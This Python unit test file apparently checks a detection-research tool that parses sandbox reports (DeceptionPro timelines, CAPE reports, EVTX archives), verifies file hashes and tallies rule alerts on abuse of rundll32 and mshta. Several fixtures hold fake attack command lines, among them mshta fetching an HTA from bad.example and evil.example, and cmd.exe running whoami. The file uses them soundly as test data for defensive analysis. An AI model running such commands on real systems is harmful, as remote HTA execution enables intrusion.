import gzip
import hashlib
import json
from pathlib import Path
import sys
import tempfile
import unittest
import zipfile

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "tools"))

from round8 import (
    extract_cape_stream,
    extract_deceptionpro,
    extract_evtx_zip,
    parse_cape_report,
    parse_deceptionpro_bytes,
    summarize,
    verify_bytes,
)

SYS = "C:\\Windows\\System32\\"


def sha256(data):
    return hashlib.sha256(data).hexdigest()


def git_blob(data):
    return hashlib.sha1(b"blob %d\0" % len(data) + data).hexdigest()


class Round8Tests(unittest.TestCase):
    def test_verify_bytes_sha256_and_git_blob(self):
        data = b"hello round 8"
        verify_bytes(data, {"path": "a", "size": len(data), "hash_kind": "sha256", "hash": sha256(data)})
        verify_bytes(data, {"path": "b", "size": len(data), "hash_kind": "git_blob", "hash": git_blob(data)})
        for bad in (
            {"path": "a", "size": len(data) + 1, "hash_kind": "sha256", "hash": sha256(data)},
            {"path": "a", "size": len(data), "hash_kind": "sha256", "hash": "0" * 64},
            {"path": "b", "size": len(data), "hash_kind": "git_blob", "hash": "0" * 40},
        ):
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                verify_bytes(data, bad)

    def test_deceptionpro_parses_single_and_double_gzip_and_dedups(self):
        doc = {
            "process_list": {
                "100": {
                    "cmd": "C:\\Windows\\explorer.exe",
                    "time": "2026-03-01 10:00:00",
                    "file_path": "C:\\Windows\\explorer.exe",
                    "children": [
                        {
                            "pid": 200,
                            "cmd": "mshta.exe https://bad.example/a.hta",
                            "time": "2026-03-01 10:00:05",
                            "file_path": SYS + "mshta.exe",
                            "network": {
                                "dns_requests": [{"DOMAIN_NAME": "bad.example", "CNAME": "1.2.3.4"}],
                                "network_connections": [
                                    {
                                        "NETWORK_ACTIVITY": [
                                            {
                                                "SOURCE": "10.0.0.5:50000",
                                                "DESTINATION": "8.8.8.8:443",
                                                "PROTOCOL": "TCP",
                                                "IS_OUTGOING": True,
                                                "TIMESTAMP": "2026-03-01 10:00:06",
                                            }
                                        ]
                                    }
                                ],
                            },
                            "documents": [{"file_path": "C:\\Temp\\opened.txt", "sha256": "abc"}],
                            "children": [
                                {
                                    "pid": 201,
                                    "cmd": "cmd.exe /c whoami",
                                    "time": "2026-03-01 10:00:07",
                                    "file_path": SYS + "cmd.exe",
                                }
                            ],
                        }
                    ],
                }
            }
        }
        raw = json.dumps(doc).encode()
        ev1, cnt = parse_deceptionpro_bytes(raw, "abcd1234_timeline.json")
        self.assertEqual(cnt["processes"], 3)
        self.assertEqual(sorted(e["EventID"] for e in ev1), [1, 1, 3, 22])  # documents[] NOT mapped to EID 11

        gz2 = gzip.compress(gzip.compress(raw))
        ev2, _ = parse_deceptionpro_bytes(gz2, "abcd1234_timeline.gz.gz")
        self.assertEqual(ev1, ev2)

        # Bare PID-keyed timeline dict (no process_list wrapper), matching real *_timeline files
        bare = json.dumps(doc["process_list"]).encode()
        ev_bare, cnt_bare = parse_deceptionpro_bytes(bare, "abcd1234_timeline.gz")
        self.assertEqual((ev_bare, cnt_bare), (ev1, cnt))

        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            src = root / "R8-DECEPTIONPRO"
            src.mkdir()
            (src / "abcd1234_timeline.gz").write_bytes(gzip.compress(raw))
            (src / "abcd1234_timeline.gz.gz").write_bytes(gz2)
            item = {
                "id": "R8-DECEPTIONPRO",
                "members": [
                    {"path": "abcd1234_timeline.gz", "size": len(gzip.compress(raw)), "hash_kind": "sha256", "hash": sha256(gzip.compress(raw))},
                    {"path": "abcd1234_timeline.gz.gz", "size": len(gz2), "hash_kind": "sha256", "hash": sha256(gz2)},
                ],
            }
            # Rewrite with exact compressed bytes so deterministic mtime doesn't change hash
            b1 = gzip.compress(raw)
            (src / "abcd1234_timeline.gz").write_bytes(b1)
            item["members"][0] = {"path": "abcd1234_timeline.gz", "size": len(b1), "hash_kind": "sha256", "hash": sha256(b1)}
            facts = extract_deceptionpro(root, item)
            self.assertEqual(facts["duplicates"], 4)
            self.assertEqual(facts["kept"], {"1": 2, "3": 1, "22": 1})
            self.assertEqual(facts["targets"], {"mshta": 1})

    def test_deceptionpro_dict_endpoints_int_outgoing_and_tick_timestamp(self):
        doc = {
            "100": {
                "cmd": "C:\\Users\\u\\wallpaper.exe",
                "time": "2026-01-14 18:27:50",
                "file_path": "C:\\Users\\u\\wallpaper.exe",
                "children": [
                    {
                        "pid": 200,
                        "cmd": "RUNDLL32.EXE USER32.DLL UpdatePerUserSystemParameters , 1 , True",
                        "time": "2026-01-14 18:27:51",
                        "file_path": SYS + "rundll32.exe",
                        "network": {
                            "network_connections": [
                                {
                                    "NETWORK_ACTIVITY": [
                                        {
                                            "SOURCE": {"IP_ADDRESS": "10.11.209.73", "PORT": 53121},
                                            "DESTINATION": {"IP_ADDRESS": "34.36.14.59", "PORT": 443},
                                            "PROTOCOL": "TCP",
                                            "IS_OUTGOING": 1,
                                            "TIMESTAMP": 185839273,
                                        },
                                        {
                                            "SOURCE": {"IP_ADDRESS": "10.11.209.73", "PORT": 53122},
                                            "DESTINATION": {"IP_ADDRESS": "34.36.14.59", "PORT": 443},
                                            "PROTOCOL": "TCP",
                                            "IS_OUTGOING": 0,
                                            "TIMESTAMP": 185839274,
                                        },
                                    ]
                                }
                            ]
                        },
                    }
                ],
            }
        }
        ev, cnt = parse_deceptionpro_bytes(json.dumps(doc).encode(), "0e3acda4_timeline.json")
        self.assertEqual(cnt["processes"], 2)
        ev3 = [e for e in ev if e["EventID"] == 3]
        self.assertEqual(len(ev3), 2)
        self.assertEqual(ev3[0]["SourceIp"], "10.11.209.73")
        self.assertEqual(ev3[0]["SourcePort"], "53121")
        self.assertEqual(ev3[0]["DestinationIp"], "34.36.14.59")
        self.assertEqual(ev3[0]["DestinationPort"], "443")
        self.assertEqual(ev3[0]["Initiated"], "true")
        self.assertEqual(ev3[0]["UtcTime"], "2026-01-14 18:27:51")
        self.assertEqual(ev3[1]["Initiated"], "false")

    def test_cape_environ_command_line_and_comma_first_seen(self):
        sample_hash = "cafebabe" * 8
        report = json.dumps({
            "target": {"file": {"name": f"{sample_hash}.exe"}},
            "behavior": {
                "processes": [
                    {
                        "process_id": 10,
                        "parent_id": 0,
                        "process_name": "svchost.exe",
                        "module_path": SYS + "svchost.exe",
                        "environ": {"CommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs"},
                        "first_seen": "2026-06-13 18:54:18,423",
                    },
                    {
                        "process_id": 20,
                        "parent_id": 10,
                        "process_name": "rundll32.exe",
                        "module_path": SYS + "rundll32.exe",
                        "environ": {"CommandLine": "C:\\Windows\\System32\\rundll32.exe C:\\Windows\\System32\\shell32.dll,SHCreateLocalServerRunDll {1} -Embedding"},
                        "first_seen": "2026-06-13 18:54:19,050",
                    },
                ],
                "processtree": [
                    {
                        "pid": 10,
                        "name": "svchost.exe",
                        "children": [
                            {
                                "pid": 20,
                                "name": "rundll32.exe",
                                "children": [
                                    {
                                        "pid": 30,
                                        "name": "cmd.exe",
                                        "module_path": SYS + "cmd.exe",
                                        "environ": {"CommandLine": "cmd.exe /c echo ok"},
                                    }
                                ],
                            }
                        ],
                    }
                ],
            },
        }).encode()
        kept, opened, mention, n_procs = parse_cape_report(report, f"benign_reports/PortableApps/reports/{sample_hash}_task_1_report.json")
        self.assertTrue(mention)
        self.assertEqual(opened, [])
        self.assertEqual(n_procs, 3)
        by_pid = {e["ProcessId"]: e for e in kept}
        self.assertEqual(by_pid["20"]["UtcTime"], "2026-06-13 18:54:19.050")
        self.assertIn("SHCreateLocalServerRunDll", by_pid["20"]["CommandLine"])
        self.assertEqual(by_pid["20"]["ParentCommandLine"], "C:\\Windows\\System32\\svchost.exe -k netsvcs")
        self.assertEqual(by_pid["30"]["CommandLine"], "cmd.exe /c echo ok")

    def test_cape_stream_skips_irrelevant_excludes_sandbox_and_resumes(self):
        sample_hash = "deadbeef" * 8
        clean_report = json.dumps({"behavior": {"processes": [{"process_id": 1, "process_name": "notepad.exe"}]}}).encode()
        mal_report = json.dumps({
            "target": {"file": {"name": f"{sample_hash}.dll"}},
            "behavior": {
                "processes": [
                    {
                        "process_id": 100,
                        "parent_id": 0,
                        "process_name": "rundll32.exe",
                        "module_path": SYS + "rundll32.exe",
                        "command_line": f"rundll32.exe C:\\Users\\cape\\{sample_hash}.dll,Start",
                        "first_seen": "2026-01-01 00:00:01",
                    },
                    {
                        "process_id": 200,
                        "parent_id": 100,
                        "process_name": "mshta.exe",
                        "module_path": SYS + "mshta.exe",
                        "command_line": "mshta.exe https://evil.example/x.hta",
                        "first_seen": "2026-01-01 00:00:05",
                    },
                    {
                        "process_id": 201,
                        "parent_id": 200,
                        "process_name": "cmd.exe",
                        "module_path": SYS + "cmd.exe",
                        "command_line": "cmd.exe /c whoami",
                        "first_seen": "2026-01-01 00:00:06",
                    },
                ],
                "processtree": [
                    {
                        "pid": 100,
                        "name": "rundll32.exe",
                        "children": [{"pid": 200, "name": "mshta.exe", "children": [{"pid": 201, "name": "cmd.exe"}]}],
                    }
                ],
            },
        }).encode()

        kept_c, opened_c, mention_c, n_c = parse_cape_report(clean_report, "clean_task_1_report.json")
        self.assertFalse(mention_c)
        self.assertEqual((kept_c, opened_c, n_c), ([], [], 0))

        kept_m, opened_m, mention_m, n_m = parse_cape_report(mal_report, f"malware_reports/reports/{sample_hash}_task_1_report.json")
        self.assertTrue(mention_m)
        self.assertEqual(n_m, 3)
        self.assertEqual(len(kept_m), 3)
        self.assertEqual(opened_m, [f"{sample_hash[:16]}-100"])

        blobs = {
            f"https://x/clean_task_1_report.json": clean_report,
            f"https://x/malware_reports/reports/{sample_hash}_task_1_report.json": mal_report,
        }
        calls = []

        def fake_dl(url):
            calls.append(url)
            return blobs[url]

        item = {
            "id": "R8-THCRULL-MAL",
            "url": "https://x/{path}",
            "members": [
                {"path": "clean_task_1_report.json", "size": len(clean_report), "hash_kind": "sha256", "hash": sha256(clean_report)},
                {"path": f"malware_reports/reports/{sample_hash}_task_1_report.json", "size": len(mal_report), "hash_kind": "sha256", "hash": sha256(mal_report)},
            ],
        }
        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            f1 = extract_cape_stream(root, item, download=fake_dl, workers=2)
            self.assertEqual((f1["reports"], f1["reports_with_mention"], f1["started_by_sandbox"]), (2, 1, 1))
            self.assertEqual(len(calls), 2)
            # Second run resumes from cache without re-downloading
            f2 = extract_cape_stream(root, item, download=fake_dl, workers=2)
            self.assertEqual(len(calls), 2)
            self.assertEqual(f1["kept"], f2["kept"])

    def test_evtx_zip_rejects_hash_mismatch(self):
        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            src = root / "R8-CERBERUS"
            src.mkdir()
            zp = src / "test.zip"
            with zipfile.ZipFile(zp, "w") as z:
                z.writestr("dummy.txt", b"x")
            item = {"id": "R8-CERBERUS", "members": [{"path": "test.zip", "size": zp.stat().st_size, "hash_kind": "git_blob", "hash": "0" * 40}]}
            with self.assertRaises(ValueError):
                extract_evtx_zip(root, item)

    def test_summarize_separates_sysmon_edr_and_cape(self):
        rows = [
            {"source": "R8-PROVCON", "host": "h1", "guid": "g1", "binary": "mshta", "pattern": "mshta https:<url>", "label": "abuse", "rules": ["M1"], "rules_r3": [], "low": []},
            {"source": "R8-THCRULL-MAL", "host": "s1", "guid": "g2", "binary": "rundll32", "pattern": "rundll32 shell32.dll,#44", "label": "abuse", "rules": ["R6"], "rules_r3": [], "low": []},
            {"source": "R8-THCRULL-BEN", "host": "b1", "guid": "g3", "binary": "rundll32", "pattern": "rundll32 clean.dll,a", "label": "benign", "rules": [], "rules_r3": ["R1"], "low": []},
        ]
        group_of = {"R8-PROVCON": "Sysmon_EDR", "R8-THCRULL-MAL": "CAPE", "R8-THCRULL-BEN": "CAPE"}
        rep = summarize(rows, set(), group_of)
        self.assertEqual(rep["Sysmon_EDR"]["abuse"]["all"]["ways"]["alerted"], 1)
        self.assertEqual(rep["Sysmon_EDR"]["abuse"]["all"]["ways_r3"]["alerted"], 0)
        self.assertEqual(rep["CAPE"]["abuse"]["all"]["ways"]["alerted"], 1)
        self.assertEqual(rep["CAPE"]["benign"]["all"]["ways"]["alerted"], 0)
        self.assertEqual(rep["CAPE"]["benign"]["all"]["ways_r3"]["alerted"], 1)

    def test_selection_matches_protocol(self):
        sel = json.loads((ROOT / "reports/round8-20261225/selection.json").read_text(encoding="utf-8"))
        by_id = {it["id"]: it for it in sel["items"]}
        self.assertEqual(sorted(by_id), ["R8-CERBERUS", "R8-DECEPTIONPRO", "R8-PROVCON", "R8-THCRULL-BEN", "R8-THCRULL-MAL"])
        self.assertEqual(len(by_id["R8-CERBERUS"]["members"]), 1)
        self.assertEqual(len(by_id["R8-PROVCON"]["members"]), 11)
        self.assertEqual(len(by_id["R8-PROVCON"]["annotations"]), 6)
        self.assertEqual(len(by_id["R8-DECEPTIONPRO"]["members"]), 16)
        self.assertEqual(len(by_id["R8-THCRULL-MAL"]["members"]), 1082)
        self.assertEqual(len(by_id["R8-THCRULL-BEN"]["members"]), 762)
        for it in sel["items"]:
            for m in it["members"]:
                self.assertNotIn("_samples/", m["path"])


if __name__ == "__main__":
    unittest.main()
